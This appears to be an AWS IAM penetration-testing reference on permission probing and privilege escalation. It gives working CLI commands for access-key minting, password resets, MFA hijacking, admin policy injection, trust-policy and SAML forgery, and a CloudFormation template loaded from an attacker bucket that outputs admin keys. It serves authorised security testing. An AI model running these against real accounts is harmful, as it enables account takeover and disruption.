
# Cloud AWS IAM & Identity — Permission Probing and Privilege Escalation

STS/AssumeRole: `references/iam-sts-abuse.md`.

Scope/ROE and severity caveats: see `cloud-aws-methodology` (incl. the
`ReadOnlyAccess`/Access-Analyzer permission-scoping approach). File-specific: many
techniques are irreversible/noisy (creating IAM users/keys, attaching/replacing
policies, rewriting trust policies, disabling MFA, rotating KMS key policies) —
note exact rollback before mutating. CloudTrail logs almost every API call
(success and deny) — assume everything here is attributable; read-only enum and
non-destructive permission confirmation first.

## Probing permissions you cannot read

The read calls come first: `references/iam-enumeration.md`.

### Stealth permission confirmation via intentional failures

When `List*`/simulator APIs are blocked, confirm a *mutating* permission
without creating durable resources by forcing a predictable post-authz
validation error — AWS evaluates IAM before returning these, so the error
itself proves the caller has the action:

```bash
aws iam create-user --user-name <existing_user>       # -> EntityAlreadyExistsException proves iam:CreateUser
aws iam create-login-profile --user-name <target> --password lower --password-reset-required
                                                        # -> PasswordPolicyViolationException proves iam:CreateLoginProfile
```

Still generates a CloudTrail event (with `errorCode` set) but leaves no new
IAM object.

### Brute-forcing unknown permissions

When you can't read your own policies directly:

| Tool | Approach |
|---|---|
| [`bf-aws-permissions`](https://github.com/carlospolop/bf-aws-permissions) | Bash script trying every `list*`/`describe*`/`get*` the CLI knows |
| [`bf-aws-perms-simulate`](https://github.com/carlospolop/bf-aws-perms-simulate) | Uses `iam:SimulatePrincipalPolicy` if you have it |
| [`aws-Perms2ManagedPolicies`](https://github.com/carlospolop/aws-Perms2ManagedPolicies) | Maps discovered permissions back to which AWS-managed policy likely grants them |
| [`Cloudtrail2IAM`](https://github.com/carlospolop/Cloudtrail2IAM) | Parses CloudTrail logs in a bucket to reconstruct what a user/role has actually done |
| [`enumerate-iam`](https://github.com/andresriancho/enumerate-iam) | Similar to bf-aws-permissions, generally less reliable |
| `weirdAAL` | Checks common enum + privesc operations across many services (coded checks only) |
| CloudSploit / Steampipe (`steampipe-mod-aws-insights`/`-perimeter`) | Hardening scanners repurposable for BF-style permission discovery |

Terraform state files (`.tfstate`) and CloudFormation templates
(commonly in buckets prefixed `cf-templates`) found in an accessible
bucket often leak the intended IAM configuration directly — check for
these during S3 recon.

## IAM Privilege Escalation Patterns

Enumerate what you have, cross this list, chain.

### Credential / session minting

**`iam:CreateAccessKey`** (+ `iam:DeleteAccessKey` if the target already
has 2 keys — the max allowed):
```bash
aws iam create-access-key --user-name <target_user>
aws iam delete-access-key --access-key-id <key_id> --user-name <target_user>   # to make room
```

**`iam:CreateLoginProfile` | `iam:UpdateLoginProfile`** — set/replace a
console password for any user:
```bash
aws iam create-login-profile --user-name <target> --no-password-reset-required --password '<pwd>'
aws iam update-login-profile --user-name <target> --no-password-reset-required --password '<pwd>'
```

**`iam:UpdateAccessKey`** — reactivate a disabled access key you already
possess:
```bash
aws iam update-access-key --access-key-id <KEY_ID> --status Active --user-name <target>
```

**`iam:CreateServiceSpecificCredential` | `iam:ResetServiceSpecificCredential`**
— mints username/password creds scoped to one service (commonly
CodeCommit), not AWS API keys:
```bash
aws iam create-service-specific-credential --user-name <target> --service-name codecommit.amazonaws.com
# Save ServiceUserName / ServicePassword, then e.g.:
git clone https://git-codecommit.<region>.amazonaws.com/v1/repos/<repo>
# Pivot on whatever the repo contains (leaked keys, config, etc.)
```

**MFA-device hijack chain** — `iam:CreateVirtualMFADevice` +
`iam:EnableMFADevice` (+ `iam:DeactivateMFADevice` if the target already
has MFA) lets you enroll an attacker-controlled MFA device on the target
identity, then request an MFA-satisfying session:
```bash
# Optional: clear existing MFA first
aws iam deactivate-mfa-device --user-name <target> --serial-number <existing-device-arn>

aws iam create-virtual-mfa-device --virtual-mfa-device-name <name> \
  --bootstrap-method Base32StringSeed --outfile /tmp/mfa-seed.txt
oathtool --base32 --totp "$(cat /tmp/mfa-seed.txt)" -w 1        # or compute TOTP manually from the seed

aws iam enable-mfa-device --user-name <target> --serial-number <device-arn> \
  --authentication-code1 <code1> --authentication-code2 <code2>

aws sts get-session-token --serial-number <device-arn> --token-code <code>
```

### Policy / group grants

**`iam:CreatePolicyVersion`** — bypasses needing `SetDefaultPolicyVersion`
by using `--set-as-default` directly:
```bash
aws iam create-policy-version --policy-arn <policy_arn> \
  --policy-document file:///path/to/admin-policy.json --set-as-default
```

**`iam:SetDefaultPolicyVersion`** alone — flip to an already-existing
permissive version:
```bash
aws iam set-default-policy-version --policy-arn <policy_arn> --version-id v2
```

**`iam:AttachUserPolicy` | `iam:AttachGroupPolicy` | `iam:AttachRolePolicy`**
(role variant also needs `sts:AssumeRole` or `iam:CreateRole` on the
target) — attach an admin-equivalent managed policy directly:
```bash
aws iam attach-user-policy --user-name <user> --policy-arn "<policy_arn>"
aws iam attach-role-policy --role-name <role> --policy-arn "<policy_arn>"
```

**`iam:PutUserPolicy` | `iam:PutGroupPolicy` | `iam:PutRolePolicy`** —
inline-policy equivalent, no need for a pre-existing managed policy:
```bash
aws iam put-user-policy --user-name <user> --policy-name <name> \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":["*"],"Resource":["*"]}]}'
```

**`iam:AddUserToGroup`** — self-add into any group whose permissions you
want to inherit:
```bash
aws iam add-user-to-group --group-name <priv_group> --user-name <self>
```

**`iam:PutUserPermissionsBoundary` | `iam:PutRolePermissionsBoundary`** —
set a permissive/no-op boundary document, effectively removing the
restriction (a boundary only *caps* the identity policy — an
`Action:"*",Resource:"*"` boundary caps nothing):
```bash
aws iam put-user-permissions-boundary --user-name <user> \
  --permissions-boundary arn:aws:iam::<acct>:policy/<allow-all-policy>
```

### Trust-policy / federation hijack

**`iam:UpdateAssumeRolePolicy`** — rewrite a role's trust policy to
allow yourself to assume it:
```bash
aws iam update-assume-role-policy --role-name <role> --policy-document file:///tmp/trust.json
# trust.json: {"Version":"2012-10-17","Statement":[{"Effect":"Allow",
#   "Principal":{"AWS":"<your_arn>"},"Action":"sts:AssumeRole"}]}
```

**`iam:UpdateSAMLProvider`** (+ `ListSAMLProviders`/`GetSAMLProvider`) —
replace the SAML IdP metadata with attacker-controlled IdP metadata, then
forge a signed SAML assertion and log in as any role that trusts the
provider. Legitimate users can't authenticate while your metadata is
live — this is disruptive, restore the original metadata immediately
after use:
```bash
aws iam get-saml-provider --saml-provider-arn "$PROVIDER_ARN" > backup.json   # restore point
aws iam update-saml-provider --saml-provider-arn "$PROVIDER_ARN" \
  --saml-metadata-document file:///tmp/attacker-idp-metadata.xml
# Forge a signed assertion for $PROVIDER_ARN / $ROLE_ARN (openssl + lxml/signxml — self-signed cert as the trusted IdP cert)
aws sts assume-role-with-saml --role-arn "$ROLE_ARN" --principal-arn "$PROVIDER_ARN" \
  --saml-assertion "$(tr -d '\n' </tmp/saml-assertion.b64)"
# Cleanup — restore original metadata from backup.json
```

**`iam:UpdateOpenIDConnectProviderThumbprint`** — add/change a trusted CA
thumbprint on an OIDC provider to enable logging in via all roles trusting
it:
```bash
aws iam update-open-id-connect-provider-thumbprint \
  --open-id-connect-provider-arn <arn> --thumbprint-list <40-char-hex-thumbprint>
```

### A tag guard that matches case

**Assumption:** a Deny on the tag key that grants access keeps principals from setting it.
**Signal:** a policy grants by `aws:PrincipalTag/<key>` or a resource tag, and the SCP, RCP or identity policy protecting the key matches `aws:TagKeys` with `StringEquals` or `StringLike`. The grant matches the tag key without case; those operators match its case.
**Where:** SCPs, RCPs, identity policies, trust policies allowing `sts:TagSession` (EKS Pod Identity, IRSA, Roles Anywhere).
**Test:** with `iam:TagRole`, `iam:TagUser`, `iam:CreateRole` or `sts:TagSession`, set the key with one letter's case changed on a principal of your own, then make one read the tag grants. State-changing: sign-off. On a role or user the new key replaces an existing one of any case: record it first (`aws iam list-role-tags --role-name "<role>"`), then remove yours (`aws iam untag-role --role-name "<role>" --tag-keys "<Key>"`) and put the old one back.

```bash
aws iam tag-role --role-name "<role>" --tags Key="<Key>",Value="<value>"
```

**Proof:** the tag is accepted and the read succeeds.
**Not it:** a guard using `ForAnyValue:StringEqualsIgnoreCase`, or one that lists the keys permitted instead of the key protected: a changed case falls outside the list.
**Siblings:** an SCP never sees `AssumeRoleWithSAML` or `AssumeRoleWithWebIdentity`, so session tags from those rest on the trust policy or an RCP.

### Credential-material exposure

**`iam:UploadSSHPublicKey`** — attach an attacker-controlled SSH key to a
user for CodeCommit access:
```bash
aws iam upload-ssh-public-key --user-name <target> --ssh-public-key-body "$(cat id_rsa.pub)"
```

**`iam:DeactivateMFADevice` | `iam:ResyncMFADevice`** — disable or
resynchronize a target's MFA as a step toward bypassing MFA-gated actions.

### `iam:PassRole` + service confused-deputy (generalized pattern)

`iam:PassRole` alone is inert — it only matters paired with a *second*
service permission that lets you launch/invoke a resource carrying that
role, and a way to read the resulting output or get code execution under
it.

The CloudFormation pattern below repeats for `lambda:CreateFunction`+`InvokeFunction`,
`ec2:RunInstances`+user-data, `glue:CreateDevEndpoint`,
`datapipeline:CreatePipeline`, `sagemaker:CreateNotebookInstance`, and
most other "attach a role to a compute/orchestration resource" APIs — see
`references/compute-ec2-access.md`, `references/serverless-containers.md`,
`references/analytics-ml.md` and `references/messaging-integration.md` for the
per-service catalog.

**`iam:PassRole` + `cloudformation:CreateStack`/`DescribeStacks`** — a
CloudFormation template can create an admin user + access key and `Output`
the key material directly:
```bash
# Template creates an AWS::IAM::User + AWS::IAM::ManagedPolicy(*:*) + AWS::IAM::AccessKey, Outputs the keys
aws cloudformation create-stack --stack-name privesc \
  --template-url https://<attacker-bucket>.s3.amazonaws.com/admin-template.json \
  --role-arn arn:aws:iam::<acct>:role/<privileged-role> --capabilities CAPABILITY_IAM
# Wait ~minutes, then:
aws cloudformation describe-stacks --stack-name privesc   # Outputs contain the admin AccessKey/SecretKey
```
